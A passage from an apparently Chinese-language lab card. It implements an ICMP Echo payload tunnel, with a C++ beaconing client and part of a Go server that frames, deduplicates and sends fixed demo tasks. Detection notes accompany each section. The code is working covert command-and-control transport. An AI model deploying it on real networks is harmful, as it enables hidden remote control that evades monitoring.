            long long dur = nowMs() - t0;  // 本次收发耗时，用于日志 duration_ms 与超时排障
            if (f.rc == 0) {  // 完全合法任务应答：记录 seq、第几次尝试、任务字节数与 RTT，内容不执行不打印
                std::string m = "valid task reply seq=" + std::to_string(seq) + " attempt=" +
                                std::to_string(attempt) + " rtt_ms=" + std::to_string(rtt);
                emitLog(1, "INFO", "echo.reply", 0, m, "", static_cast<long long>(task.data.size()), dur);
                break;
            }
            std::string err = std::string(f.code) + ": " + f.detail;
            if (f.rc == 4) {  // 权限失败重传无意义：立即记 ERROR 并返回退出码 4
                emitLog(3, "ERROR", "icmp.perm", 4, "ICMP permission denied; aborting", err);
                return f;
            }
            if (attempt < cfg.maxAttempts) {  // 仍有重传额度（重传总次数 <=3）：保持同一 seq 重发
                std::string m = "echo attempt " + std::to_string(attempt) + "/" +
                                std::to_string(cfg.maxAttempts) + " failed; retransmit same seq=" + std::to_string(seq);
                emitLog(2, "WARN", "echo.retry", f.rc, m, err, static_cast<long long>(req.size()), dur);
                waitInterruptible(std::min<uint32_t>(cfg.timeoutMs, 300u));  // 重传前短暂停顿，形成可观测重试簇
            } else {  // 重传耗尽（已达 maxAttempts-1 <=3 次重传）：放弃本条并换 seq
                std::string m = "retransmits exhausted for seq=" + std::to_string(seq) + "; advance seq";
                emitLog(2, "WARN", "echo.seq_change", f.rc, m, err, static_cast<long long>(req.size()), dur);
            }
        }
        seq = nextSeq(seq);  // 本轮无论成功还是重传耗尽都换 seq；下一轮重传中途仍保持新 seq 不变
        if (!g_stop.load() && (cfg.rounds == 0 || round < cfg.rounds)) {
            emitLog(0, "DEBUG", "beacon.sleep", 0, "fixed interval sleep before next round", "", -1, cfg.intervalMs);
            waitInterruptible(cfg.intervalMs);  // 固定周期休眠不加 jitter，便于复现固定周期特征
        }
    }
    return ok();  // 单轮网络失败不影响进程最终退出码；外层收到 0 并正常关闭 ICMP 句柄
}
```
条件：见卡头前提；客户端需管理员权限与防火墙放行 ICMP；`cfg.maxAttempts` 已被限制在 1–4（重传次数 0–3），`replyBuf` 在循环外分配一次复用。
检测/噪声：每轮产生固定间隔（默认约 5s，含 RTT 与重传开销）的 ICMP Echo 请求；正常时一次请求配一次任务 Echo Reply，异常时表现为同一 payload seq 最多 4 个连续 Echo Request 重传簇（ICMP 头 `icmp_seq` 逐次递增）后跳到新 payload seq 周期；内核普通回包若存在会额外产生一对 type=0 回显包。

### 7. 客户端离线自检与程序入口

本段给出 `runSelftest`（验证 CRC32 标准向量、帧往返、5 类坏帧拒绝与 IPv4 解析，全程零网络调用）、`run`（串联 CLI、四层配置合并、自检分支或网络主循环）与 `main`（捕获未预期异常并按 D02 短码输出 `fatal` 日志后返回 0–4 退出码）。

```cpp
// ICMP_Echo载荷隧道.cpp 第 7/7 段：客户端离线自检与程序入口
// runSelftest：只读内存自检，不调用 IcmpCreateFile、不建套接字；成功返回 rc=0 并向 stdout 写摘要，失败返回 rc=3。
Failure runSelftest(size_t maxPayload) {
    // 标准 CRC32-IEEE 校验向量 "123456789" 的期望值为 0xCBF43926（两端共用同一判据）
    const uint8_t vec[] = {'1','2','3','4','5','6','7','8','9'};
    if (crc32Ieee(vec, 9) != 0xCBF43926u) return makeFail(3, "E_VERIFY", "crc32 known-vector failed");
    std::vector<uint8_t> sample = {'L','A','B','-','D','A','T','A'};  // 8B 固定测试 data
    std::vector<uint8_t> frame = encodeFrame(kTypeProbe, 0x1234, sample, maxPayload);
    Frame dec;  // 正向往返：编码后解码必须 type/seq/data 完全一致
    if (frame.empty() || decodeFrame(frame.data(), frame.size(), maxPayload, dec).rc != 0 ||
        dec.type != kTypeProbe || dec.seq != 0x1234 || dec.data != sample)
        return makeFail(3, "E_VERIFY", "frame round-trip mismatch");
    Frame bad;
    std::vector<uint8_t> m1 = frame; m1[0] ^= 0xFF;  // 负例 1：magic 被篡改
    if (decodeFrame(m1.data(), m1.size(), maxPayload, bad).rc == 0) return makeFail(3, "E_VERIFY", "bad magic accepted");
    std::vector<uint8_t> m2 = frame; m2.back() ^= 0x01;  // 负例 2：CRC32 尾字节被篡改
    if (decodeFrame(m2.data(), m2.size(), maxPayload, bad).rc == 0) return makeFail(3, "E_VERIFY", "bad crc accepted");
    std::vector<uint8_t> m3 = frame; m3[7] = 0x7F;  // 负例 3：len 字段与实际长度不符
    if (decodeFrame(m3.data(), m3.size(), maxPayload, bad).rc == 0) return makeFail(3, "E_VERIFY", "bad len accepted");
    if (decodeFrame(frame.data(), kFrameOverhead - 1, maxPayload, bad).rc == 0)
        return makeFail(3, "E_VERIFY", "truncated frame accepted");  // 负例 4：总长不足 13B
    std::vector<uint8_t> m5(maxPayload + 1, 0);  // 负例 5：总帧长超过 <ICMP_MAX_PAYLOAD>
    if (decodeFrame(m5.data(), m5.size(), maxPayload, bad).rc == 0) return makeFail(3, "E_VERIFY", "oversize accepted");
    IPAddr ip = 0;
    if (!parseIpv4Literal("127.0.0.1", ip) || ip != static_cast<IPAddr>(127u | (1u << 24)))
        return makeFail(3, "E_VERIFY", "IPv4 literal byte order wrong");
    if (parseIpv4Literal("256.1.1.1", ip) || parseIpv4Literal("192.0.2.01", ip) || parseIpv4Literal("1.2.3", ip))
        return makeFail(3, "E_VERIFY", "invalid IPv4 literal accepted");
    std::printf("selftest ok: crc32_vector=1 roundtrip=1 negative=5 ipv4=1 network_io=0\n");
    emitLog(1, "INFO", "selftest.ok", 0, "offline frame/CRC/IPv4 selftest passed; no IcmpCreateFile called");
    return ok();
}
// run：业务入口，集中组织命令行、配置合并、自检与网络主循环；返回 D02 退出码（0/1/2/3/4）。
int run(int argc, char** argv) {
    Options o; std::string err;
    CliResult cr = parseCli(argc, argv, o, err);
    if (cr == CliResult::kHelp) { printUsage(); return 0; }  // --help 不读配置直接退出 0
    if (cr == CliResult::kError) {  // 参数语法错误按 E_ARG(1) 记 fatal 并退出 1
        emitLog(3, "ERROR", "fatal", 1, "invalid command line", "E_ARG: " + err); return 1;
    }
    ClientConfig cfg; Failure cf = loadAndMerge(o, cfg);
    if (cf.rc != 0) {  // 配置层失败按 Failure 自带 rc 与短码退出（1/3/4）
        emitLog(3, "ERROR", "fatal", cf.rc, "config load/validation failed", std::string(cf.code) + ": " + cf.detail);
        return cf.rc;
    }
    std::string cm = "icmp config merged timeout_ms=" + std::to_string(cfg.timeoutMs) +
        " max_payload=" + std::to_string(cfg.maxPayload) + " interval_ms=" + std::to_string(cfg.intervalMs);
    emitLog(1, "INFO", "config.loaded", 0, cm);
    if (o.selftest) { Failure sf = runSelftest(cfg.maxPayload); return sf.rc; }  // 自检分支零网络 I/O
    Failure f = runClientLoop(cfg);  // 网络主循环：正常跑完或 Ctrl+C 返回 0，权限错误返回 4
    if (f.rc != 0) emitLog(3, "ERROR", "fatal", f.rc, "client loop aborted", std::string(f.code) + ": " + f.detail);
    else emitLog(1, "INFO", "icmp.stop", 0, "client finished rounds or received stop signal");
    return f.rc;
}
}  // namespace
// main：程序入口；捕获 CardError 之外的 std::exception 与未知异常统一归 E_INTERNAL(2)，避免无日志崩溃。
int main(int argc, char** argv) {
    try { return run(argc, argv); }
    catch (const std::exception& e) {  // 标准异常（如内存分配失败）记 fatal 后返回退出码 2
        emitLog(3, "ERROR", "fatal", 2, "unexpected std::exception", std::string("E_INTERNAL: ") + e.what());
        return 2;
    } catch (...) {  // 非标准异常同样兜底为退出码 2，不输出未知内容
        emitLog(3, "ERROR", "fatal", 2, "unknown exception", "E_INTERNAL: unknown exception");
        return 2;
    }
}
```
条件：见卡头前提；`--selftest` 可在普通权限下离线验证编解码（仍需通过 `<ICMP_MAX_PAYLOAD>` 等配置范围校验），正式收发需管理员权限与 ICMP 防火墙放行。
检测/噪声：`--selftest` 仅写 stdout 摘要与 stderr `selftest.ok` 日志，不发 ICMP、不调用 `IcmpCreateFile`；`main` 捕获异常仅产生 stderr 自产日志。

### 8. Go 服务端包声明、默认变量、类型与 D02 日志

本段给出服务端 `ICMP_Echo载荷隧道.go` 的包声明、全部导入、构建期可覆盖的默认变量（供 `go build -ldflags "-X main.listenHostDefault=..."` 覆盖靶场默认值，见 D02 第 6.2 节）、帧常量、配置与错误类型，以及写 `os.Stderr` 的 JSON Lines 日志函数 `emitLog`。`failInfo` 为 `nil` 表示成功，非空时 `rc` 取 0–4 分类码。

```go
// ICMP_Echo载荷隧道.go 第 1/6 段：Go 服务端包声明、默认变量、类型与 D02 日志
// R-C2X-63 ICMP Echo 载荷隧道 Go 服务端；仅已授权隔离靶场运行，下发固定演示任务串且不执行任何命令。
package main

import (
	"bytes"
	"context"
	"encoding/binary"
	"encoding/json"
	"errors"
	"fmt"
	"hash/crc32"
	"io"
	"net"
	"net/netip"
	"os"
	"os/signal"
	"strconv"
	"strings"
	"sync"
	"syscall"
	"time"
	"unicode/utf8"

	"golang.org/x/net/icmp"
	"golang.org/x/net/ipv4"
)

// 构建期可用 -ldflags "-X main.<var>=<value>" 覆盖；只能填靶场回环或阈值，不填真实凭据与公网地址。
var (
	configPathDefault    = "./cskf.json"
	listenHostDefault    = "127.0.0.1"
	timeoutMsDefault     = "1500"
	maxPayloadDefault    = "512"
	logLevelDefault      = "INFO"
)

const (
	frameOverhead   = 13               // magic4 + type1 + seq2 + len2 + CRC32(4)
	typeProbe       = 0x01             // 客户端上行探测载荷类型
	typeTask        = 0x02             // 服务端下行演示任务载荷类型
	maxCfgBytes     = 1 << 20          // D02 配置文件 1 MiB 上限
	dedupTTL        = 120 * time.Second // 去重缓存有效期：覆盖 1+3 次重传窗口
	maxDedupEntries = 4096             // 去重表容量硬上限，防内存无限增长
)

var magicBytes = []byte{'C', 'S', 'K', 'F'} // 4B 帧 magic，与客户端 kMagic 一致

// failInfo：非 nil 表示失败；rc 取 D02 第 5.1 节 0–4，code 为 E_* 短码，detail 只放简短原因。
type failInfo struct {
	rc     int
	code   string
	detail string
}

// appConfig：四层合并并通过校验后的服务端配置；Network 与 MaxRequests 来自 CLI 专有选项。
type appConfig struct {
	listenHost  string
	network     string
	logLevel    string
	timeoutMs   int
	maxPayload  int
	maxRequests int
}

// cliOptions：命令行解析结果；cli 键为 JSON 字段名，network/maxRequestsRaw 为非占位符专有项。
type cliOptions struct {
	configPath     string
	explicitConfig bool
	selftest       bool
	help           bool
	network        string
	maxRequestsRaw string
	cli            map[string]string
}

var (
	logMu    sync.Mutex // 串行化 stderr 写行，防多字节半行交错
	gLogLvl  = 1       // 0=DEBUG, 1=INFO, 2=WARN, 3=ERROR；单主 goroutine 模型下仅主循环读写
)

// levelNum：把日志级别字符串映射为 0..3；非法值返回 -1（配置阶段据此判 E_ARG）。
func levelNum(s string) int {
	switch s {
	case "DEBUG":
		return 0
	case "INFO":
		return 1
	case "WARN":
		return 2
	case "ERROR":
		return 3
	}
	return -1
}

// emitLog：按 D02 4.1 写一行 UTF-8 JSON 到 stderr；输入级别、事件名、rc、msg 与可选失败/字节数/耗时。
// 低于阈值或写失败不影响主流程；可选字段用「非空/非负才写入 map」避免输出 null；ICMP 无端口故省略 remote_addr。
func emitLog(level, event string, rc int, msg string, f *failInfo, bytesN int, durMs int64) {
	lvl := levelNum(level)
	if lvl < 0 || lvl < gLogLvl {
		return
	}
	if len(msg) > 256 { // msg 截断到 256 字节上限，避免超 D02 约束
		msg = msg[:256]
	}
	obj := map[string]any{
		"ts": time.Now().UTC().Format("2006-01-02T15:04:05.000") + "Z", // RFC 3339 UTC 毫秒带 Z
		"level": level, "component": "icmp-server", "event": event,
		"session_id": "", "task_id": "", "rc": rc, "msg": msg,
	}
	if f != nil { // 失败时附加 E_* 短码与原因，整体限长 256 字节
		errText := f.code + ": " + f.detail
		if len(errText) > 256 {
			errText = errText[:256]
		}
		obj["err"] = errText
	}
	if bytesN >= 0 { // bytes 表示本次处理的载荷帧字节数，不是缓冲区容量
		obj["bytes"] = bytesN
	}
	if durMs >= 0 {
		obj["duration_ms"] = durMs
	}
	b, err := json.Marshal(obj) // map[string]any 均为可序列化基础类型，正常不会失败
	if err != nil {
		return
	}
	logMu.Lock()
	defer logMu.Unlock()
	_, _ = os.Stderr.Write(append(b, '\n')) // 追加换行并整行写出
}
```
条件：见卡头前提；本段需 Go 1.21+ 与 `golang.org/x/net v0.24.0`（在临时模块目录 `go get golang.org/x/net@v0.24.0` 并 `go mod verify`）；所有导入均在后续段实际使用。
检测/噪声：无独立网络行为；`emitLog` 只向 stderr 写 JSON 行，不打开监听 socket，日志不含载荷原文。

### 9. Go 服务端严格 JSON 读取与四层取值辅助

本段实现 `readJSONObject` 与 `mergeString`/`mergeUint`/`parseStrictU32`。`readJSONObject` 用 `json.Decoder` token 流逐键读取并记录已见键名，拒绝 BOM、非 UTF-8、超 1 MiB、空文件、重复键、顶层非对象与尾随数据。`mergeUint` 显式拒绝 JSON `null`（Go 的 `json.Unmarshal` 把 `null` 反序列化进数值变量不报错而是留 0，这是常见坑）、浮点、负数与带引号字符串，CLI 解析失败归 `E_ARG`，环境变量/JSON 解析失败归 `E_VERIFY`。

```go
// ICMP_Echo载荷隧道.go 第 2/6 段：Go 服务端严格 JSON 读取与四层取值辅助
// readJSONObject：读取并解析配置文件为顶层键到 RawMessage 的映射；输入 path 与是否显式指定，返回 map 与失败信息。
// 显式缺失 E_ARG(1)、读取权限拒绝 E_PERM(4)、默认缺失返回空 map 并记 WARN；语法/编码问题统一 E_JSON(3)。
func readJSONObject(path string, explicit bool) (map[string]json.RawMessage, *failInfo) {
	f, err := os.Open(path)
	if err != nil {
		if errors.Is(err, os.ErrPermission) {
			return nil, &failInfo{4, "E_PERM", "config open permission denied"}
		}
		if errors.Is(err, os.ErrNotExist) && !explicit { // 默认路径不存在跳过文件层
			emitLog("WARN", "config.load", 1, "default config missing; skipped", &failInfo{1, "E_ARG", "no default file"}, -1, -1)
			return map[string]json.RawMessage{}, nil
		}
		return nil, &failInfo{1, "E_ARG", "explicit config file missing or unreadable"}
	}
	defer f.Close()
	// LimitReader 最多多读 1 字节用于判断是否超限，避免超大文件撑爆内存
	raw, err := io.ReadAll(io.LimitReader(f, maxCfgBytes+1))
	if err != nil {
		return nil, &failInfo{3, "E_JSON", "config read failed"}
	}
	if len(raw) > maxCfgBytes {
		return nil, &failInfo{3, "E_JSON", "config exceeds 1 MiB limit"}
	}
	if bytes.HasPrefix(raw, []byte{0xEF, 0xBB, 0xBF}) { // 拒绝 UTF-8 BOM
		return nil, &failInfo{3, "E_JSON", "UTF-8 BOM not allowed"}
	}
	if len(raw) == 0 || !utf8.Valid(raw) {
		return nil, &failInfo{3, "E_JSON", "config empty or invalid UTF-8"}
	}
	dec := json.NewDecoder(bytes.NewReader(raw))
	tok, err := dec.Token() // 第一个非空白 token 必须是左花括号
	if err != nil || tok != json.Delim('{') {
		return nil, &failInfo{3, "E_JSON", "top-level JSON must be object"}
	}
	out := map[string]json.RawMessage{}
	for dec.More() {
		kt, err := dec.Token() // 读取对象键
		if err != nil {
			return nil, &failInfo{3, "E_JSON", "malformed object key"}
		}
		key, ok := kt.(string)
		if !ok { // JSON 对象键必为字符串，类型断言失败说明语法异常
			return nil, &failInfo{3, "E_JSON", "object key not string"}
		}
		if _, dup := out[key]; dup { // map 去重检查拒绝重复键（encoding/json 默认后值覆盖前值）
			return nil, &failInfo{3, "E_JSON", "duplicate key: " + key}
		}
		var rm json.RawMessage
		if err := dec.Decode(&rm); err != nil { // 只取原始 JSON 片段，类型留到 merge* 核对
			return nil, &failInfo{3, "E_JSON", "malformed value for key " + key}
		}
		out[key] = rm
	}
	if endTok, err := dec.Token(); err != nil || endTok != json.Delim('}') { // 必须以右花括号闭合
		return nil, &failInfo{3, "E_JSON", "unclosed or malformed JSON object"}
	}
	if _, err := dec.Token(); err != io.EOF { // 闭合后再读应直接 EOF，否则存在尾随内容
		return nil, &failInfo{3, "E_JSON", "trailing content after JSON object"}
	}
	return out, nil
}

// lookupVal：按 CLI > CSKF_* 环境变量 > JSON 取原始字符串；layer 返回 3=CLI、1=env、2=JSON、0=默认；onlyStr 时 JSON 非字符串返回 E_VERIFY。
func lookupVal(cli map[string]string, obj map[string]json.RawMessage, key, def string) (string, int, *failInfo) {
	if v, ok := cli[key]; ok { // 第 1 层：命令行参数
		return v, 3, nil
	}
	if v := os.Getenv("CSKF_" + strings.ToUpper(key)); v != "" { // 第 2 层：CSKF_ 前缀环境变量
		return v, 1, nil
	}
	if raw, ok := obj[key]; ok { // 第 3 层：JSON 字段，显式拒绝 null（Unmarshal null 到 string 不报错）
		if string(raw) == "null" {
			return "", 0, &failInfo{3, "E_VERIFY", "field " + key + " must be string, got null"}
		}
		var s string
		if err := json.Unmarshal(raw, &s); err != nil {
			return "", 0, &failInfo{3, "E_VERIFY", "field " + key + " must be JSON string"}
		}
		return s, 2, nil
	}
	return def, 0, nil // 第 4 层：编译期/构建期默认值
}

// parseStrictU32：解析 1–10 位十进制无符号整数（禁正负号、空白与前导零），防溢出；失败返回 false。
func parseStrictU32(s string) (uint64, bool) {
	if len(s) == 0 || len(s) > 10 || (len(s) > 1 && s[0] == '0') {
		return 0, false
	}
	for i := 0; i < len(s); i++ {
		if s[i] < '0' || s[i] > '9' {
			return 0, false
		}
	}
	v, err := strconv.ParseUint(s, 10, 32)
	return v, err == nil
}

// mergeUint：合并 uint32 数值配置；JSON 层须为无引号整数词法（拒绝 null/浮点/字符串），CLI 错归 E_ARG、env/JSON 错归 E_VERIFY。
func mergeUint(cli map[string]string, obj map[string]json.RawMessage, key, def string) (uint64, *failInfo) {
	if v, ok := cli[key]; ok { // 命令行字符串数字解析失败属参数错误 E_ARG(1)
		n, ok2 := parseStrictU32(v)
		if !ok2 {
			return 0, &failInfo{1, "E_ARG", "invalid CLI uint for " + key}
		}
		return n, nil
	}
	if raw, ok := obj[key]; ok && os.Getenv("CSKF_"+strings.ToUpper(key)) == "" { // 无更高层 env 时读 JSON
		if len(raw) == 0 || string(raw) == "null" || raw[0] == '"' {
			return 0, &failInfo{3, "E_VERIFY", "field " + key + " must be JSON number"}
		}
		n, ok2 := parseStrictU32(string(raw)) // 直接校验词法：拒绝 1.5、1e3、-1 等 uint 外形式
		if !ok2 {
			return 0, &failInfo{3, "E_VERIFY", "field " + key + " not uint32 decimal"}
		}
		return n, nil
	}
	s, layer, f := lookupVal(cli, obj, key, def) // 环境变量层或编译默认
	if f != nil {
		return 0, f
	}
	n, ok2 := parseStrictU32(s)
	if !ok2 { // 走到这里只会是环境变量（默认常量由代码保证合法）
		if layer == 1 {
			return 0, &failInfo{3, "E_VERIFY", "env numeric value malformed for " + key}
		}
		return 0, &failInfo{3, "E_VERIFY", "macro default invalid for " + key}
	}
	return n, nil
}
```
条件：见卡头前提；`mergeUint` 只负责词法与 JSON 类型核对，最终数值上下限由 `loadConfig` 在下一小节统一按 `E_ARG` 校验。
检测/噪声：纯内存与只读文件操作；读取配置文件仅在打开时产生文件访问，未知 JSON 字段忽略且不打印其值。

### 10. Go 服务端命令行解析与四层配置合并校验

本段实现 `printUsage`、`parseArgs`（自定义参数扫描以保证退出码走 D02 的 0–4 而非 `flag` 包默认的退出码 2）、IPv4 字面量校验和 `loadConfig`。`listen_host` 用 `netip.ParseAddr` 严格校验 IPv4 字面量（`netip` 本身拒绝前导零八进制歧义）；`network` 只接受 `ip4:icmp` 或 `udp4`；`listen_host` 为 `0.0.0.0` 时只允许在隔离靶场临时使用。

```go
// ICMP_Echo载荷隧道.go 第 3/6 段：Go 服务端命令行解析与四层配置合并校验
// printUsage：向 stdout 输出服务端用法与权限提示；无失败分支。
func printUsage() {
	fmt.Printf("ICMP Echo payload tunnel server (R-C2X-63, isolated lab only)\n" +
		"  --config <file> --listen-host <ipv4> --icmp-timeout-ms <ms> --icmp-max-payload <bytes>\n" +
		"  --log-level DEBUG|INFO|WARN|ERROR --network ip4:icmp|udp4 --max-requests <n>\n" +
		"  --selftest --help\n" +
		"  note: ip4:icmp requires admin/SOCK_RAW on Windows or root/CAP_NET_RAW on Linux;\n" +
		"        udp4 uses Linux non-privileged ping socket (net.ipv4.ping_group_range).\n")
}

// parseArgs：解析 os.Args[1:] 为 cliOptions；未知参数、缺值返回 E_ARG；--help 设置 help 标志由 main 退出 0。
func parseArgs(args []string) (cliOptions, *failInfo) {
	o := cliOptions{configPath: configPathDefault, network: "ip4:icmp", maxRequestsRaw: "0", cli: map[string]string{}}
	for i := 0; i < len(args); i++ {
		a := args[i]
		switch a {
		case "--help": // 帮助模式立即返回，不继续校验后续参数
			o.help = true
			return o, nil
		case "--selftest":
			o.selftest = true
			continue
		}
		if i+1 >= len(args) { // 其余选项都需要一个参数值
			return o, &failInfo{1, "E_ARG", "missing value for " + a}
		}
		v := args[i+1]
		i++ // 已消费下一个元素，推进游标
		switch a {
		case "--config":
			o.configPath, o.explicitConfig = v, true
		case "--listen-host":
			o.cli["listen_host"] = v
		case "--icmp-timeout-ms":
			o.cli["icmp_timeout_ms"] = v
		case "--icmp-max-payload":
			o.cli["icmp_max_payload"] = v
		case "--log-level":
			o.cli["log_level"] = v
		case "--network":
			o.network = v
		case "--max-requests":
			o.maxRequestsRaw = v
		default:
			return o, &failInfo{1, "E_ARG", "unknown server argument: " + a}
		}
	}
	return o, nil
}

// validIPv4Literal：用 netip.ParseAddr 校验严格 IPv4 字面量（Is4 排除 IPv6 与 IPv4-mapped IPv6 混写）；不含端口。
func validIPv4Literal(s string) bool {
	addr, err := netip.ParseAddr(s)
	return err == nil && addr.Is4() && !addr.Is4In6()
}

// loadConfig：读取 JSON 并合并四层参数；类型/词法错误返回 E_VERIFY 或 E_JSON，范围/枚举越界返回 E_ARG。
func loadConfig(o *cliOptions) (appConfig, *failInfo) {
	cfg := appConfig{}
	path := o.configPath
	if !o.explicitConfig { // CSKF_CONFIG 环境变量优先于默认 ./cskf.json，且属显式指定路径
		if envCfg := os.Getenv("CSKF_CONFIG"); envCfg != "" {
			path, o.explicitConfig = envCfg, true
		}
	}
	obj, f := readJSONObject(path, o.explicitConfig)
	if f != nil {
		return cfg, f
	}
	cfg.listenHost, _, f = lookupVal(o.cli, obj, "listen_host", listenHostDefault)
	if f != nil {
		return cfg, f
	}
	cfg.logLevel, _, f = lookupVal(o.cli, obj, "log_level", logLevelDefault)
	if f != nil {
		return cfg, f
	}
	tm, f := mergeUint(o.cli, obj, "icmp_timeout_ms", timeoutMsDefault)
	if f != nil {
		return cfg, f
	}
	mp, f := mergeUint(o.cli, obj, "icmp_max_payload", maxPayloadDefault)
	if f != nil {
		return cfg, f
	}
	mr, okMr := parseStrictU32(o.maxRequestsRaw) // 非占位符专有选项 --max-requests：仅十进制且 0..1000000
	if !okMr || mr > 1000000 {
		return cfg, &failInfo{1, "E_ARG", "--max-requests out of range 0..1000000"}
	}
	if o.network != "ip4:icmp" && o.network != "udp4" {
		return cfg, &failInfo{1, "E_ARG", "--network must be ip4:icmp or udp4"}
	}
	if !validIPv4Literal(cfg.listenHost) {
		return cfg, &failInfo{1, "E_ARG", "listen_host must be IPv4 literal"}
	}
	if levelNum(cfg.logLevel) < 0 || tm < 100 || tm > 10000 || mp < 64 || mp > 1400 {
		return cfg, &failInfo{1, "E_ARG", "timeout/max_payload/log_level out of allowed range"}
	}
	cfg.timeoutMs, cfg.maxPayload, cfg.maxRequests, cfg.network = int(tm), int(mp), int(mr), o.network
	return cfg, nil
}
```
条件：见卡头前提；本段只做参数与文件配置处理，不调用 `net.ListenPacket` 或创建原始套接字。
检测/噪声：无独立网络行为；参数或配置非法时由 `main` 写 `fatal` 日志并按 rc=1/3/4 退出。

### 11. Go 服务端帧编解码与按 payload seq 去重的演示任务队列

本段实现与客户端完全对齐的 `encodeFrame`/`decodeFrame`/`fixedDataLen`（`seq`/`len`/CRC32 均大端）和纯内存的 `taskService`。`handle` 先做帧合法性检查，再按 `(srcIP, payload seq)` 查缓存：同字节重传直接回放缓存 Echo Reply 帧、不推进任务游标（`dup=true`）；同 `seq` 不同字节记 `E_FRAG` 冲突丢弃；新逻辑 `seq` 才从固定演示模板生成与上行等长的 ASCII 任务块并编码。所有返回切片的缓存项均独立拷贝或新建，不复用读缓冲别名。

```go
// ICMP_Echo载荷隧道.go 第 4/6 段：Go 服务端帧编解码与按 payload seq 去重的演示任务队列
// fixedDataLen：与客户端一致的固定演示 data 长度 min(maxPayload-13, 128)；maxPayload 已保证 >=64。
func fixedDataLen(maxPayload int) int {
	room := maxPayload - frameOverhead
	if room < 128 {
		return room
	}
	return 128
}

// encodeFrame：构造 magic+type+seq+len+data+CRC32 大端线序帧；长度超 maxPayload 或超 uint16 上限返回 false。
func encodeFrame(typ byte, seq uint16, data []byte, maxPayload int) ([]byte, bool) {
	if len(data) > 65535 || len(data)+frameOverhead > maxPayload { // 先检查长度预算，避免 uint16 截断
		return nil, false
	}
	n := len(data)
	out := make([]byte, n+frameOverhead) // 新建独立切片，调用方可安全长期持有
	copy(out[0:4], magicBytes)           // 偏移 0..3：magic "CSKF"
	out[4] = typ                         // 偏移 4：type
	binary.BigEndian.PutUint16(out[5:7], seq)
	binary.BigEndian.PutUint16(out[7:9], uint16(n))
	copy(out[9:9+n], data)
	// 对前 9+n 字节计算 IEEE CRC32 并以大端写入尾部 4 字节
	crc := crc32.ChecksumIEEE(out[:9+n])
	binary.BigEndian.PutUint32(out[9+n:9+n+4], crc)
	return out, true
}

// decodeFrame：校验总长上下限、magic、len 精确相等与 CRC32；成功时返回独立拷贝的 data，失败 data 为 nil。
func decodeFrame(buf []byte, maxPayload int) (byte, uint16, []byte, *failInfo) {
	total := len(buf)
	if total < frameOverhead {
		return 0, 0, nil, &failInfo{3, "E_FRAME", "frame shorter than 13 bytes"}
	}
	if total > maxPayload {
		return 0, 0, nil, &failInfo{3, "E_FRAME", "frame exceeds ICMP_MAX_PAYLOAD"}
	}
	if !bytes.Equal(buf[:4], magicBytes) {
		return 0, 0, nil, &failInfo{3, "E_VERIFY", "magic mismatch"}
	}
	declared := int(binary.BigEndian.Uint16(buf[7:9]))
	if declared != total-frameOverhead { // len 必须精确等于实际 data 字节数，拒绝截断或夹带尾巴
		return 0, 0, nil, &failInfo{3, "E_FRAME", "declared len != actual data length"}
	}
	wantCRC := binary.BigEndian.Uint32(buf[9+declared : 13+declared])
	if crc32.ChecksumIEEE(buf[:9+declared]) != wantCRC {
		return 0, 0, nil, &failInfo{3, "E_VERIFY", "CRC32 mismatch"}
	}
	data := append([]byte(nil), buf[9:9+declared]...) // 深拷贝脱离复用的读缓冲
	return buf[4], binary.BigEndian.Uint16(buf[5:7]), data, nil
}

// fixedTaskBlock：生成固定长度的演示任务字节（模板字符串 + '.' 填充），保证回包与请求自定义帧等长；绝不执行。
func fixedTaskBlock(taskIdx, maxPayload int) []byte {
	n := fixedDataLen(maxPayload)
	b := make([]byte, n)
	for i := range b { // 先用 '.' 填满固定长度区域，形成恒定块长
		b[i] = '.'
	}
	tag := fmt.Sprintf("LAB-DEMO-TASK-%02d", taskIdx+1) // 确定性测试标签，仅作载荷内容观察
	copy(b, tag)
	return b
}

// peerKey：去重键由来源 IPv4 字符串与自定义载荷 payload seq 组成，不使用 ICMP 头里的 Seq（Windows 驱动分配）。
type peerKey struct {
	ip  string
	seq uint16
}

// dedupEntry：缓存同一逻辑请求的原始帧字符串与应答帧字节，以及过期时刻。
type dedupEntry struct {
	reqStr string
	reply  []byte
	expire time.Time
}

// taskService：去重表 + 演示任务游标；只在主循环单 goroutine 内访问，无需加锁。
type taskService struct {
	maxPayload int
	entries    map[peerKey]dedupEntry
	cursor     uint64 // 演示任务模板游标：仅新逻辑 seq 推进，重传回放不推进
	ops        uint64 // 累计通过校验的探测帧数，用于周期清理过期项
}

// prune：删除已过期的去重缓存项；纯内存遍历，最多 maxDedupEntries 项。
func (s *taskService) prune(now time.Time) {
	for k, ent := range s.entries {
		if !now.Before(ent.expire) { // expire <= now 即过期
			delete(s.entries, k)
		}
	}
}

// handle：处理一条已剥离 ICMP 头的自定义载荷 raw；返回 (应答帧, 是否去重回放, 日志事件名, 失败信息)。
// 非 nil fail 时调用方只记 WARN 日志、不回应用层帧；成功时 event 为 "task.reply"（新任务）或 "task.dedup"（重传缓存回放）。
func (s *taskService) handle(srcIP string, raw []byte, now time.Time) ([]byte, bool, string, *failInfo) {
	typ, seq, _, df := decodeFrame(raw, s.maxPayload)
	if df != nil { // magic/CRC/len/总长不合法直接拒包，不回应也不写缓存
		return nil, false, "frame.reject", df
	}
	if typ != typeProbe { // 只接受上行 TYPE_PROBE(0x01)，未知类型判 E_TYPE
		return nil, false, "frame.reject", &failInfo{3, "E_TYPE", "payload type != 0x01 probe"}
	}
	s.ops++
	if s.ops%64 == 0 { // 每 64 个合法请求顺带清理一次过期缓存，摊薄开销
		s.prune(now)
	}
	key := peerKey{ip: srcIP, seq: seq}
	if ent, ok := s.entries[key]; ok {
		if now.Before(ent.expire) { // 缓存未过期才参与幂等去重判断
			if ent.reqStr == string(raw) { // string(raw) 做一次不可变拷贝，比较完整帧字节
				return ent.reply, true, "task.dedup", nil // 回放旧应答；Marshal 只读该切片不改写
			}
			// 同一 (源IP, payload seq) 却携带不同字节：判 seq 重用冲突，不覆盖旧缓存也不回包
			return nil, false, "frame.seq_conflict", &failInfo{3, "E_FRAG", "seq reused with different frame"}
		}
	}
	// 未命中或已过期：视为新的逻辑请求，推进演示游标并生成等长任务帧（seq 回填请求的 payload seq）
	taskIdx := int(s.cursor % 8) // 8 种固定模板循环演示，便于观察下行内容周期变化
	task := fixedTaskBlock(taskIdx, s.maxPayload)
	rep, okEnc := encodeFrame(typeTask, seq, task, s.maxPayload)
	if !okEnc { // 长度预算在入口处已保证，此处仅防御性兜底
		return nil, false, "frame.reject", &failInfo{3, "E_FRAME", "task encode exceeds max payload"}
	}
